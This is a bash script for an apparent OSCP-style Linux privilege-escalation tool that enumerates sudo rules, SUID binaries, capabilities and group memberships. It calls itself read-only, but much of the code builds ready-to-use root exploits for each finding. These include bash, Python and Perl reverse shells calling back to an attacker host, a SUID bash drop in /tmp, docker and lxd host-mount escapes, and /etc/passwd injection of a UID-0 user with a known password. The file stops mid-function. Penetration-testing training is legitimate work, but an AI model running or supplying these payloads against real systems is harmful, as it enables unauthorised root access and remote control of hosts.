#!/usr/bin/env bash
# ==============================================================================
# Hunt-PrivEsc v1.9 — Linux Privilege Escalation Enumeration Framework
# OSCP Compliant: READ-ONLY enumeration. No exploitation, no credential extraction.
# All exploit references are COMMENTED OPERATOR GUIDANCE — the tool never executes them.
#
# SAFETY NOTE: This tool is STRICTER than linpeas. It does NOT:
#   - Brute force passwords (linpeas does: su brute)
#   - Make network requests (linpeas does: curl metadata endpoints)
#   - Mount filesystems (linpeas does: cgroup mount tests)
#   - Capture packets (linpeas does: dumpcap test)
#   - Execute Python scripts (linpeas does: capability probe)
#
# 3 commands this tool uses that linpeas does not (all READ-ONLY):
#   ssh-keygen -y -P "" -f <key>  — tests if SSH key has no passphrase (reads only)
#   ldd <suid_binary>             — shows shared library deps (reads ELF headers)
#   readelf -d <binary>           — shows RPATH/RUNPATH (pure binary parser)
#
# Usage: ./hunt-privesc.sh [OPTIONS]
#   -h, --help        Show help
#   -html             Generate HTML report
#   -json             Generate JSON export
#   -exam             ExamMode (CRITICAL+HIGH only)
#   -lhost IP         Kali IP for operator commands
#   -lport PORT       Listener port (default 443)
#   -watch SECONDS    Process monitor duration (0=skip)
#   -budget SECONDS   Max scan time (default 300)
#   -skip2            Skip deep enumeration (fast scan only)
#   -o FILE           Output base filename
# ==============================================================================

set -o pipefail
export LC_ALL=C

# ==============================================================================
# GLOBALS
# ==============================================================================
HP_VERSION="1.9"
HP_START_TIME="$(date +%s)"
SECONDS=0
TOTAL_BUDGET=300
BUDGET_EXCEEDED=0

LHOST=""
LPORT="443"
TARGET_IP=""

DO_HTML=0
DO_JSON=0
EXAM_MODE=0
SKIP_PASS2=0
WATCH_SECONDS=0
OUTPUT_FILE="hp-report"

declare -a FINDINGS
FINDING_COUNTER=0

declare -a GAPS
SKIPPED_CHECKS=0

CRIT_COUNT=0
HIGH_COUNT=0
MED_COUNT=0
LOW_COUNT=0
INVESTIGATE_COUNT=0

# ==============================================================================
# CLEANUP + SIGNAL HANDLING
# ==============================================================================
cleanup() {
    rm -f "/tmp/.hp_proc_baseline_$$" "/tmp/.hp_proc_seen_$$" "/tmp/.hp_proc_intervals_$$" 2>/dev/null
    rm -f "${OUTPUT_FILE}.html.tmp."* "${OUTPUT_FILE}.json.tmp."* 2>/dev/null
}
trap cleanup EXIT INT TERM

# ==============================================================================
# COLOR SYSTEM
# ==============================================================================
setup_colors() {
    if [ -t 1 ] && command -v tput >/dev/null 2>&1 && [ "$(tput colors 2>/dev/null || echo 0)" -ge 8 ]; then
        RST="$(tput sgr0)";   BLD="$(tput bold)"
        RED="$(tput setaf 1)";  GRN="$(tput setaf 2)";  YEL="$(tput setaf 3)"
        BLU="$(tput setaf 4)";  MAG="$(tput setaf 5)";  CYN="$(tput setaf 6)"
        WHT="$(tput setaf 7)";  DIM=$'\033[2m'
    elif [ -t 1 ]; then
        RST=$'\033[0m';  BLD=$'\033[1m';  DIM=$'\033[2m'
        RED=$'\033[31m'; GRN=$'\033[32m'; YEL=$'\033[33m'
        BLU=$'\033[34m'; MAG=$'\033[35m'; CYN=$'\033[36m'; WHT=$'\033[37m'
    else
        RST=""; BLD=""; DIM=""; RED=""; GRN=""; YEL=""; BLU=""; MAG=""; CYN=""; WHT=""
    fi
    C_RESET="$RST"; C_BOLD="$BLD"; C_RED="$RED"; C_GREEN="$GRN"
    C_YELLOW="$YEL"; C_BLUE="$BLU"; C_MAGENTA="$MAG"; C_CYAN="$CYN"; C_WHITE="$WHT"
}

# ==============================================================================
# ARGUMENT PARSING
# ==============================================================================
show_help() {
    cat << 'HELPEOF'
Hunt-PrivEsc v1.7 — Linux Privilege Escalation Enumeration (OSCP Read-Only)

USAGE:  ./hunt-privesc.sh [OPTIONS]

OPTIONS:
    -h, --help         Show this help
    -html              Generate HTML report
    -json              Generate JSON export
    -exam              ExamMode: CRITICAL + HIGH only
    -lhost IP          Kali/attacker IP (<LHOST> in operator commands)
    -lport PORT        Listener port (default 443)
    -watch SECONDS     Process monitor duration (0=skip, 180=3min)
    -budget SECONDS    Max scan time (default 300)
    -skip2             Skip Pass 2 (deep enumeration)
    -o FILE            Output base filename (default: hp-report)

OSCP COMPLIANT: 100% READ-ONLY. No exploitation. No credential extraction.
HELPEOF
}

parse_args() {
    while [ $# -gt 0 ]; do
        case "$1" in
            -h|--help)   show_help; exit 0 ;;
            -html)       DO_HTML=1; shift ;;
            -json)       DO_JSON=1; shift ;;
            -exam)       EXAM_MODE=1; shift ;;
            -lhost)      LHOST="$2"; shift 2 ;;
            -lport)      LPORT="$2"; shift 2 ;;
            -w|-watch)   WATCH_SECONDS="$2"; shift 2 ;;
            -budget)     TOTAL_BUDGET="$2"; shift 2 ;;
            -skip2)      SKIP_PASS2=1; shift ;;
            -o)          OUTPUT_FILE="$2"; shift 2 ;;
            *)           echo "Unknown option: $1" >&2; exit 1 ;;
        esac
    done
}

# ==============================================================================
# UTILITY FUNCTIONS
# ==============================================================================

detect_target_ip() {
    local ip=""
    command -v ip >/dev/null 2>&1 && ip="$(ip -4 -o addr show scope global 2>/dev/null | awk '{print $4}' | cut -d/ -f1 | head -n1)"
    [ -z "$ip" ] && command -v hostname >/dev/null 2>&1 && ip="$(hostname -I 2>/dev/null | awk '{print $1}')"
    TARGET_IP="${ip:-127.0.0.1}"
}

resolve_placeholders() {
    local text="$1"
    local user; user="$(id -un 2>/dev/null || whoami 2>/dev/null || echo 'user')"
    text="${text//<LHOST>/${LHOST:-LHOST}}"
    text="${text//<LPORT>/${LPORT:-443}}"
    text="${text//<TARGET>/${TARGET_IP:-TARGET}}"
    text="${text//<USER>/${user}}"
    printf '%s' "$text"
}

check_budget() {
    if (( SECONDS >= TOTAL_BUDGET )); then
        if (( BUDGET_EXCEEDED == 0 )); then
            track_gap "Budget of ${TOTAL_BUDGET}s exceeded at ${SECONDS}s — remaining checks skipped"
        fi
        BUDGET_EXCEEDED=1
        return 1
    fi
    return 0
}

track_gap() {
    local reason="$1"
    GAPS+=("$reason")
    SKIPPED_CHECKS=$(( SKIPPED_CHECKS + 1 ))
}

safe_path() {
    local path="$1" parent
    [[ -e "$path" && ! -L "$path" ]] || return 1
    parent="${path%/*}"
    while [[ -n "$parent" && "$parent" != "/" ]]; do
        [[ -L "$parent" ]] && return 1
        parent="${parent%/*}"
    done
    return 0
}

read_sysctl() {
    local key="$1" procpath val=""
    procpath="/proc/sys/${key//.//}"
    [ -r "$procpath" ] && val="$(cat "$procpath" 2>/dev/null)"
    [ -z "$val" ] && command -v sysctl >/dev/null 2>&1 && val="$(sysctl -n "$key" 2>/dev/null)"
    printf '%s' "$val"
}

ver_lt() {
    local a="$1" b="$2"
    [ "$a" = "$b" ] && return 1
    local lowest; lowest="$(printf '%s\n%s\n' "$a" "$b" | sort -V | head -n1)"
    [ "$lowest" = "$a" ]
}

score_to_rank() {
    local score="$1"
    if   [ "$score" -ge 90 ]; then echo "CRITICAL"
    elif [ "$score" -ge 75 ]; then echo "HIGH"
    elif [ "$score" -ge 50 ]; then echo "MEDIUM"
    else echo "LOW"
    fi
}

rank_color() {
    case "$1" in
        CRITICAL)    printf '%s' "${RED}${BLD}" ;;
        HIGH)        printf '%s' "$YEL" ;;
        INVESTIGATE) printf '%s' "$MAG" ;;
        MEDIUM)      printf '%s' "$GRN" ;;
        LOW|*)       printf '%s' "$DIM" ;;
    esac
}

# ==============================================================================
# ADD FINDING
# ==============================================================================
add_finding() {
    local pivot="$1" kind="$2" score target why exploitref
    if [[ "$3" =~ ^(CRITICAL|HIGH|MEDIUM|LOW|INVESTIGATE|INFO)$ ]]; then
        score="$4"; target="$5"; why="$6"; exploitref="$7"
    else
        score="$3"; target="$4"; why="$5"; exploitref="$6"
    fi
    local rank; rank="$(score_to_rank "$score")"
    if [ "$EXAM_MODE" -eq 1 ] && [ "$rank" != "CRITICAL" ] && [ "$rank" != "HIGH" ]; then return 0; fi
    FINDING_COUNTER=$(( FINDING_COUNTER + 1 ))
    local id="HP-$(printf '%03d' "$FINDING_COUNTER")"
    local ts; ts="$(date '+%H:%M:%S')"
    local res_exploit res_why
    res_exploit="$(resolve_placeholders "$exploitref")"
    res_why="$(resolve_placeholders "$why")"
    local flat_exploit flat_why flat_target
    flat_exploit="$(printf '%s' "$res_exploit" | tr '|' '\246' | awk 'BEGIN{ORS="\\n"}{print}')"
    flat_why="$(printf '%s' "$res_why" | tr '|' '\246' | awk 'BEGIN{ORS="\\n"}{print}')"
    flat_target="$(printf '%s' "$target" | tr '|\n' '\246 ')"
    FINDINGS+=("${id}|${pivot}|${kind}|${rank}|${score}|${flat_target}|${flat_why}|${flat_exploit}|${ts}")
    local col; col="$(rank_color "$rank")"
    printf '  %s[%s s=%s]%s %s -> %s\n' "$col" "$rank" "$score" "$RST" "$kind" "$target"
}

# ==============================================================================
# OUTPUT HELPERS
# ==============================================================================
write_section() { printf '\n%s%s=== %s ===%s\n' "$BLU" "$BLD" "$1" "$RST"; }
write_track()   { printf '  %s[TRACK]%s %s\n' "$CYN" "$RST" "$1"; }
write_sniff()   { printf '  %s[SNIFF]%s %s\n' "$BLU" "$RST" "$1"; }
write_growl()   { printf '  %s[GROWL]%s %s\n' "$YEL" "$RST" "$1"; }
write_bite()    { printf '  %s[BITE!]%s %s\n' "${RED}${BLD}" "$RST" "$1"; }
write_cmd()     { printf '      %s# %s%s\n' "$GRN" "$(resolve_placeholders "$1")" "$RST"; }
log_section()   { write_section "$@"; }
log_info()      { write_track "$@"; }

# ==============================================================================
# PORTABLE HELPERS
# ==============================================================================
_hpe_can_write() { [ -e "$1" ] && [ -w "$1" ]; }
_hpe_basename()  { printf '%s\n' "${1##*/}"; }
_hpe_timeout() { local secs="$1"; shift; if command -v timeout >/dev/null 2>&1; then timeout "$secs" "$@"; else "$@"; fi; }
safe_find() { local t="$1"; shift; if command -v timeout >/dev/null 2>&1; then timeout "${t}s" find "$@" 2>/dev/null; else find "$@" 2>/dev/null; fi; }

_HPE_USER="$(id -un 2>/dev/null)"
_HPE_UID="$(id -u 2>/dev/null)"
_HPE_GROUPS="$(id -Gn 2>/dev/null)"
CURRENT_USER="$_HPE_USER"
CURRENT_GROUPS="$_HPE_GROUPS"

# --- Versioned interpreter helpers: versioned interpreter + stat verification ---
_hpe_strip_version() {
    local n="$1"
    case "$n" in
        python3|python3.*|python3[0-9]*)       echo "python3" ;;
        python2|python2.*|python2[0-9]*)       echo "python" ;;
        perl5|perl5.*|perl[0-9]*)              echo "perl" ;;
        ruby[0-9]|ruby[0-9].*|ruby[0-9][0-9]*) echo "ruby" ;;
        php[0-9]|php[0-9].*|php[0-9][0-9]*)    echo "php" ;;
        *)                                     echo "$n" ;;
    esac
}
_hpe_is_suid() {
    local f="$1" mode
    mode="$(stat -c '%a' -- "$f" 2>/dev/null)" || return 1
    [ -z "$mode" ] && return 1
    while [ "${#mode}" -lt 4 ]; do mode="0$mode"; done
    case "${mode:0:1}" in 4|5|6|7) return 0 ;; *) return 1 ;; esac
}
_hpe_is_sgid() {
    local f="$1" mode
    mode="$(stat -c '%a' -- "$f" 2>/dev/null)" || return 1
    [ -z "$mode" ] && return 1
    while [ "${#mode}" -lt 4 ]; do mode="0$mode"; done
    case "${mode:0:1}" in 2|3|6|7) return 0 ;; *) return 1 ;; esac
}
_hpe_gtfo_class() { printf '%s' "$1" | cut -d'|' -f3; }
_hpe_gtfo_cmd()   { printf '%s' "$1" | cut -d'|' -f5-; }

# ==============================================================================
# DUAL-VARIANT EXPLOITATION COMMAND BUILDER  (Hunt-PrivEsc)
# ------------------------------------------------------------------------------
# Every privesc finding gets BOTH an interactive/reverse-shell path (VARIANT A)
# and a SUID-bash drop (VARIANT B), formatted for the add_finding exploitref
# field. Commands are reference text only - Hunt-PrivEsc never executes them.
#
# Placeholders resolved by resolve_placeholders(): <LHOST> <LPORT> <TARGET> <USER>
# Returned strings use literal "\n" line separators, matching the exploitref
# convention already used across the tool.
# ==============================================================================

# --- shared payloads -----------------------------------------------------------
# VARIANT A payload: connect-back bash (catch with: nc -lvnp <LPORT>)
_HPE_RSHELL='bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1'
# VARIANT B payload: copy bash, set the SUID bit; run later with: /tmp/rootbash -p
_HPE_SUIDCP='cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash'

# Line separators (literal backslash-n, flattened later by add_finding).
_HPE_HDR_A='# =========================================================\n# METHOD A -- Reverse shell (nc -lvnp <LPORT> on Kali)\n# =========================================================\n# [KALI]   rlwrap nc -lvnp <LPORT>'
_HPE_VSEP='\n# =========================================================\n# METHOD B -- SUID bash (PERSISTENT -- recommended for OSCP)\n# =========================================================\n'
# Footer appended after VARIANT B so the operator remembers how to cash it in.
_HPE_ROOTBASH_RUN='# [TARGET] /tmp/rootbash -p\n# NEXT STEPS:\n#   whoami (confirm root)\n#   cat /root/proof.txt\n#   Check sudo -l for further pivoting'

# ------------------------------------------------------------------------------
# _hpe_literal_replace <text> <payload>
#
# Replaces every {PAYLOAD} token in <text> with <payload>, LITERALLY. Done with
# a prefix/suffix splice loop rather than ${t//pat/rep} because bash 5.1+ treats
# an unescaped '&' in a //-replacement as "the matched text" - and the reverse
# shell payload ('bash -i >& ... 0>&1') is full of '&'. This loop is also
# portable back to bash 3.2.
# ------------------------------------------------------------------------------
_hpe_literal_replace() {
    local t="$1" p="$2" out="" pre
    while [ "$t" != "${t#*\{PAYLOAD\}}" ]; do
        pre="${t%%\{PAYLOAD\}*}"
        out="$out$pre$p"
        t="${t#*\{PAYLOAD\}}"
    done
    printf '%s%s' "$out" "$t"
}

# ------------------------------------------------------------------------------
# _hpe_exploit_variants <template>
#
# Generic builder. <template> is a command line containing the token {PAYLOAD}
# exactly where a shell command is injected to run AS ROOT. Renders the template
# twice - once with the reverse-shell payload, once with the SUID bash-copy
# payload - and returns both, separated by the VARIANT B marker.
#
#   _hpe_exploit_variants "sudo awk 'BEGIN{system(\"{PAYLOAD}\")}'"
# ------------------------------------------------------------------------------
_hpe_exploit_variants() {
    local tmpl="$1"
    local a b
    a="$(_hpe_literal_replace "$tmpl" "$_HPE_RSHELL")"
    b="$(_hpe_literal_replace "$tmpl" "$_HPE_SUIDCP")"
    printf '%s\n%s%s%s\n%s' \
        "$_HPE_HDR_A" "$a" "$_HPE_VSEP" "$b" "$_HPE_ROOTBASH_RUN"
}

# ------------------------------------------------------------------------------
# _hpe_dual_emit <variant_a_body> <variant_b_body>
#
# Low-level assembler for vectors whose two variants are NOT a single-payload
# substitution (vim, less, nmap, /etc/passwd, ...). Wraps the two bodies with
# the VARIANT A / VARIANT B headers. Callers that drop /tmp/rootbash append the
# rootbash footer inside variant_b_body themselves.
# ------------------------------------------------------------------------------
_hpe_dual_emit() {
    local va="$1" vb="$2"
    printf '%s\n# [TARGET] %s%s# [TARGET] %s' "$_HPE_HDR_A" "$va" "$_HPE_VSEP" "$vb"
}

# ------------------------------------------------------------------------------
# _hpe_dual_exploit <context> <binpath> [extra]
#
#   context : sudo | suid | cap | group | file
#   binpath : full path or bare name of the binary / unit of interest
#   extra   : context-specific hint (capability string, group name, or - for the
#             'file' context - the writable target file)
#
# Returns a ready-to-store exploitref string carrying BOTH variants. Falls back
# to a generic templated pair when the binary is known to spawn a root shell but
# has no hand-written entry.
#
#   local exploit_cmds
#   exploit_cmds="$(_hpe_dual_exploit "sudo" "/usr/bin/find")"
#   add_finding "P4_SUDO" "SUDO_GTFO" "CRITICAL" 97 "sudo find" "$why" "$exploit_cmds"
# ------------------------------------------------------------------------------
_hpe_dual_exploit() {
    local ctx="$1" binpath="$2" extra="$3"
    local base bare
    bare="${binpath##*/}"
    if command -v _hpe_strip_version >/dev/null 2>&1; then
        base="$(_hpe_strip_version "$bare")"
    else
        case "$bare" in
            python3|python3.*|python3[0-9]*) base="python3" ;;
            python|python2|python2.*)        base="python" ;;
            perl5|perl[0-9]*)                base="perl" ;;
            ruby[0-9]*|ruby[0-9].*)          base="ruby" ;;
            *)                               base="$bare" ;;
        esac
    fi

    local a b

    # ========================= CAPABILITIES (cap_setuid) ======================
    if [ "$ctx" = "cap" ]; then
        case "$base" in
            python3|python)
                a="# $binpath has cap_setuid+ep - the binary self-elevates, no sudo needed\n"
                a+="$binpath -c 'import os; os.setuid(0); os.system(\"$_HPE_RSHELL\")'"
                b="$binpath -c 'import os; os.setuid(0); os.system(\"$_HPE_SUIDCP\")'\n$_HPE_ROOTBASH_RUN"
                _hpe_dual_emit "$a" "$b"; return 0 ;;
            perl)
                a="# $binpath has cap_setuid+ep\n"
                a+="$binpath -e 'use POSIX qw(setuid); POSIX::setuid(0); system(\"$_HPE_RSHELL\");'"
                b="$binpath -e 'use POSIX qw(setuid); POSIX::setuid(0); system(\"$_HPE_SUIDCP\");'\n$_HPE_ROOTBASH_RUN"
                _hpe_dual_emit "$a" "$b"; return 0 ;;
            ruby)
                a="# $binpath has cap_setuid+ep\n"
                a+="$binpath -e 'Process::Sys.setuid(0); exec(\"$_HPE_RSHELL\")'"
                b="$binpath -e 'Process::Sys.setuid(0); exec(\"/bin/sh\",\"-c\",\"$_HPE_SUIDCP\")'\n$_HPE_ROOTBASH_RUN"
                _hpe_dual_emit "$a" "$b"; return 0 ;;
            node|nodejs)
                a="# $binpath has cap_setuid+ep\n"
                a+="$binpath -e 'process.setuid(0); require(\"child_process\").execSync(\"$_HPE_RSHELL\",{stdio:\"inherit\"})'"
                b="$binpath -e 'process.setuid(0); require(\"child_process\").execSync(\"$_HPE_SUIDCP\")'\n$_HPE_ROOTBASH_RUN"
                _hpe_dual_emit "$a" "$b"; return 0 ;;
            *)
                a="# $binpath has cap_setuid+ep but no scripted setuid(0) wrapper is known.\n"
                a+="# Call setuid(0) then exec a shell, e.g. via its scripting/plugin interface, then: $_HPE_RSHELL"
                b="# As above, but run instead: $_HPE_SUIDCP\n$_HPE_ROOTBASH_RUN"
                _hpe_dual_emit "$a" "$b"; return 0 ;;
        esac
    fi

    # ========================= GROUP MEMBERSHIP ===============================
    if [ "$ctx" = "group" ]; then
        case "$base" in
            docker)
                a="# Member of the 'docker' group == root-equivalent (talks to the root docker daemon)\n"
                a+="docker run -v /:/mnt --rm -it alpine chroot /mnt bash"
                b="docker run -v /:/mnt --rm -it alpine sh -c 'cp /mnt/bin/bash /mnt/tmp/rootbash; chmod +s /mnt/tmp/rootbash'\n$_HPE_ROOTBASH_RUN"
                _hpe_dual_emit "$a" "$b"; return 0 ;;
            lxd|lxc)
                a="# Member of the 'lxd'/'lxc' group == root-equivalent via a privileged container\n"
                a+="# Import a small image (e.g. alpine), then:\n"
                a+="lxc init alpine r -c security.privileged=true\n"
                a+="lxc config device add r host disk source=/ path=/mnt/root recursive=true\n"
                a+="lxc start r; lxc exec r -- chroot /mnt/root bash"
                b="lxc exec r -- chroot /mnt/root sh -c 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash'\n$_HPE_ROOTBASH_RUN"
                _hpe_dual_emit "$a" "$b"; return 0 ;;
        esac
    fi

    # ========================= WRITABLE FILES =================================
    if [ "$ctx" = "file" ]; then
        case "$base" in
            passwd)  # extra/binpath == /etc/passwd writable
                a="# /etc/passwd is writable -> add a second UID-0 user with a known password\n"
                a+="# generate a hash:  openssl passwd -1 -salt xyz Passw0rd!\n"
                a+="echo 'hax:\$1\$xyz\$ljHTBFjVOBR.Gy4L4LejZ0:0:0:root:/root:/bin/bash' >> /etc/passwd\n"
                a+="su hax    # password: Passw0rd!"
                b="# Variant B: overwrite root's own hash field (root often has x -> /etc/shadow)\n"
                b+="# generate a hash:  openssl passwd -1 -salt xyz Passw0rd!\n"
                b+="sed -i 's#^root:[^:]*:#root:\$1\$xyz\$ljHTBFjVOBR.Gy4L4LejZ0:#' /etc/passwd\n"
                b+="su root    # password: Passw0rd!"
                _hpe_dual_emit "$a" "$b"; return 0 ;;
        esac
    fi

    # ========================= SUID / SUDO binaries ===========================
    # Hand-written dual variants for the most common GTFOBins vectors. For SUID
    # the binary already runs as root; for sudo it is prefixed with 'sudo'.
    local pfx=""
    [ "$ctx" = "sudo" ] && pfx="sudo "

    case "$base" in
        find)
            a="$pfx$binpath . -maxdepth 0 -exec bash -c '$_HPE_RSHELL' \\;"
            b="$pfx$binpath . -maxdepth 0 -exec /bin/sh -c '$_HPE_SUIDCP' \\;\n$_HPE_ROOTBASH_RUN"
            _hpe_dual_emit "$a" "$b"; return 0 ;;

        vim|vi|rvim|view)
            a="$pfx$binpath -c ':!bash'        # :!bash spawns an interactive root shell\n"
            a+="# reverse-shell form: $pfx$binpath -c ':!bash -c \"$_HPE_RSHELL\"'"
            b="$pfx$binpath -c ':!cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash'\n$_HPE_ROOTBASH_RUN"
            _hpe_dual_emit "$a" "$b"; return 0 ;;

        python3|python)
            a="$pfx$binpath -c 'import os,pty,socket;s=socket.socket();s.connect((\"<LHOST>\",<LPORT>));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn(\"/bin/bash\")'"
            b="$pfx$binpath -c 'import os; os.system(\"$_HPE_SUIDCP\")'\n$_HPE_ROOTBASH_RUN"
            _hpe_dual_emit "$a" "$b"; return 0 ;;

        perl)
            a="$pfx$binpath -e 'use Socket;\$i=\"<LHOST>\";\$p=<LPORT>;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in(\$p,inet_aton(\$i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/bash -i\");'"
            b="$pfx$binpath -e 'system(\"$_HPE_SUIDCP\")'\n$_HPE_ROOTBASH_RUN"
            _hpe_dual_emit "$a" "$b"; return 0 ;;

        env)
            a="$pfx$binpath /bin/bash -c '$_HPE_RSHELL'"
            b="$pfx$binpath /bin/bash -c '$_HPE_SUIDCP'\n$_HPE_ROOTBASH_RUN"
            _hpe_dual_emit "$a" "$b"; return 0 ;;

        awk|gawk|mawk)
            a="$pfx$binpath 'BEGIN{system(\"$_HPE_RSHELL\")}'"
            b="$pfx$binpath 'BEGIN{system(\"$_HPE_SUIDCP\")}'\n$_HPE_ROOTBASH_RUN"
            _hpe_dual_emit "$a" "$b"; return 0 ;;

        less|more)
            a="$pfx$binpath /etc/profile    # then at the pager prompt type:  !bash\n"
            a+="# reverse-shell form at the prompt:  !bash -c \"$_HPE_RSHELL\""
            b="# at the pager prompt type:  !cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\n$_HPE_ROOTBASH_RUN"
            _hpe_dual_emit "$a" "$b"; return 0 ;;

        nmap)
            a="# OLD nmap (<5.21) interactive mode:\n"
            a+="$pfx$binpath --interactive        # then:  !sh   (or:  nmap> !bash)\n"
            a+="# NEW nmap (NSE):\n"
            a+="echo 'os.execute(\"/bin/sh -c \\\"$_HPE_RSHELL\\\"\")' > /tmp/x.nse; $pfx$binpath --script=/tmp/x.nse"
            b="# OLD: $pfx$binpath --interactive  then:  !cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash\n"
            b+="# NEW: echo 'os.execute(\"$_HPE_SUIDCP\")' > /tmp/x.nse; $pfx$binpath --script=/tmp/x.nse\n$_HPE_ROOTBASH_RUN"
            _hpe_dual_emit "$a" "$b"; return 0 ;;

        bash|sh|dash|zsh|ksh)
            a="$pfx$binpath          # already a root shell - or connect back:\n"
            a+="$pfx$binpath -c '$_HPE_RSHELL'"
            b="$pfx$binpath -c '$_HPE_SUIDCP'\n$_HPE_ROOTBASH_RUN"
            _hpe_dual_emit "$a" "$b"; return 0 ;;

        ruby)
            a="$pfx$binpath -e 'exec \"/bin/bash\",\"-c\",\"$_HPE_RSHELL\"'"
            b="$pfx$binpath -e 'exec \"/bin/sh\",\"-c\",\"$_HPE_SUIDCP\"'\n$_HPE_ROOTBASH_RUN"
            _hpe_dual_emit "$a" "$b"; return 0 ;;

        php)
            a="$pfx$binpath -r 'system(\"$_HPE_RSHELL\");'"
            b="$pfx$binpath -r 'system(\"$_HPE_SUIDCP\");'\n$_HPE_ROOTBASH_RUN"
            _hpe_dual_emit "$a" "$b"; return 0 ;;

        node|nodejs)
            a="$pfx$binpath -e 'require(\"child_process\").execSync(\"$_HPE_RSHELL\",{stdio:\"inherit\"})'"
            b="$pfx$binpath -e 'require(\"child_process\").execSync(\"$_HPE_SUIDCP\")'\n$_HPE_ROOTBASH_RUN"
            _hpe_dual_emit "$a" "$b"; return 0 ;;

        *.sh|*.bash)
            # sudo /path/to/script.sh - exploit only if the script (or its dir) is writable.
            a="# sudo runs $binpath as root. Check writability first:\n"
            a+="ls -la $binpath; ls -ld \"\$(dirname $binpath)\"\n"
            a+="# If the script is writable, append a reverse shell then invoke via sudo:\n"
            a+="echo '$_HPE_RSHELL' >> $binpath\n"
            a+="sudo $binpath"
            b="# If the script is writable, append the SUID drop instead:\n"
            b+="echo '$_HPE_SUIDCP' >> $binpath\n"
            b+="sudo $binpath\n$_HPE_ROOTBASH_RUN\n"
            b+="# If only the DIRECTORY is writable: mv $binpath $binpath.bak; craft a replacement; sudo $binpath"
            _hpe_dual_emit "$a" "$b"; return 0 ;;

        *)
            # Unknown binary that runs as root: fall back to the generic template.
            # It injects {PAYLOAD} after '-c', which covers most shells/wrappers;
            # verify against GTFOBins (https://gtfobins.github.io/#$base) for the
            # binary-specific escape syntax.
            local tmpl="$pfx$binpath"
            tmpl="# verify the exact escape on GTFOBins: https://gtfobins.github.io/#$base\n$tmpl -c '{PAYLOAD}'"
            _hpe_exploit_variants "$tmpl"; return 0 ;;
    esac
}


# --- module helper: stat-based writability metadata ---
check_writable_with_meta() {
    local path="$1"
    [[ -e "$path" && ! -L "$path" ]] || return 1
    local meta; meta="$(stat -c '%a %u %g %U %G %F' -- "$path" 2>/dev/null)" || return 1
    local mode uid gid uname gname ftype
    read -r mode uid gid uname gname ftype <<< "$meta"
    [[ -n "$mode" ]] || return 1
    local bits=$((8#$mode))
    local world_writable=0 group_writable=0
    (( bits & 2 ))  && world_writable=1
    (( bits & 16 )) && group_writable=1
    printf '%s|%s|%s|%s|%s|%s|%s|%s\n' "$mode" "$uid" "$gid" "$uname" "$gname" "$ftype" "$world_writable" "$group_writable"
}

# ==============================================================================

# ==============================================================================
_hpe_first_writable_path_dir() {
    (
        IFS=':'
        for d in $PATH; do
            [ -n "$d" ] && [ -d "$d" ] && [ -w "$d" ] && { printf '%s' "$d"; break; }
        done
    )
}

# --- internal helper: does $content use CMD as a bare word (no leading path)?
# Excludes matches preceded by a path/word char so /usr/bin/gzip does NOT count.
_hpe_uses_bare_cmd() {
    local content="$1" cmd="$2"
    printf '%s\n' "$content" \
        | grep -Eq "(^|[^[:alnum:]_./-])${cmd}([[:space:]]|\$|;|\"|'|\\\`|\\|)"
}

enum_sudo_script_analysis() {
    write_section "P3B: SUDO SCRIPT CONTENT ANALYSIS"
    check_budget || { write_growl "Budget exceeded — skipping P3B"; return 0; }

    # Prefer non-interactive sudo listing; never block on a password prompt.
    local sudo_out
    sudo_out="$(_hpe_timeout 5 sudo -n -l 2>/dev/null)"
    if [ -z "$sudo_out" ]; then
        track_gap "P3B: 'sudo -n -l' returned nothing (no cached creds / no sudo) — script analysis skipped"
        return 0
    fi

    # Disable globbing for the whole parse: sudo rules legitimately contain '*',
    # and unquoted expansion would otherwise glob them against the filesystem.
    local _hpe_glob_was_on=0
    case "$-" in *f*) : ;; *) _hpe_glob_was_on=1; set -f ;; esac

    local IFS_SAVE="$IFS"
    local line cmdpart seg binary binbase interp script_target

    # ===== Per-rule analysis (CHECKS 1-6) =====================================
    while IFS= read -r line; do
        # Must contain a ')' (end of user/host spec) followed somewhere by a path.
        case "$line" in *")"*"/"*) : ;; *) continue ;; esac
        # Focus on passwordless rules for now.
        printf '%s\n' "$line" | grep -q 'NOPASSWD' || continue

        # Everything after the last ')' is the command spec.
        cmdpart="${line##*\)}"
        # Strip sudo tags that can appear before each command.
        cmdpart="$(printf '%s\n' "$cmdpart" \
            | sed -E 's/(NOPASSWD:|PASSWD:|SETENV:|NOSETENV:|NOEXEC:|EXEC:|FOLLOW:|NOFOLLOW:|MAIL:|NOMAIL:|LOG_INPUT:|NOLOG_INPUT:|LOG_OUTPUT:|NOLOG_OUTPUT:)//g')"

        # Split the spec on commas into individual command definitions.
        IFS=','
        for seg in $cmdpart; do
            IFS="$IFS_SAVE"

            # Trim surrounding whitespace.
            seg="$(printf '%s' "$seg" | sed -E 's/^[[:space:]]+//; s/[[:space:]]+$//')"
            [ -z "$seg" ] && { IFS=','; continue; }

            # First whitespace-delimited token is the binary/script path.
            binary="${seg%%[[:space:]]*}"
            case "$binary" in
                ALL|'') IFS=','; continue ;;
                /bin/bash|/bin/sh|/usr/bin/bash|/usr/bin/sh|/bin/dash|/usr/bin/dash)
                    IFS=','; continue ;;   # plain shells handled by GTFOBins module
                /*) : ;;
                *)  IFS=','; continue ;;   # not an absolute path — skip
            esac

            # Determine whether $binary is itself an interpreter. If so, the real
            # script to analyse is its first absolute-path file argument.
            binbase="$(_hpe_basename "$binary")"
            interp=""
            case "$(_hpe_strip_version "$binbase")" in
                python|python3) interp="python" ;;
                perl)           interp="perl"   ;;
                ruby)           interp="ruby"   ;;
                node)           interp="node"   ;;
                php)            interp="php"     ;;
            esac

            script_target="$binary"
            if [ -n "$interp" ]; then
                script_target=""
                local _arg
                for _arg in ${seg#"$binary"}; do
                    case "$_arg" in
                        /*) [ -f "$_arg" ] && { script_target="$_arg"; break; } ;;
                    esac
                done
            fi

            # ---------- CHECK 1: writable sudo target (CRITICAL 97) ----------
            if [ -n "$script_target" ] && [ -f "$script_target" ] && [ -w "$script_target" ]; then
                add_finding "P3B" "SUDO_SCRIPT_WRITABLE" 97 \
                    "NOPASSWD target is WRITABLE: $script_target" \
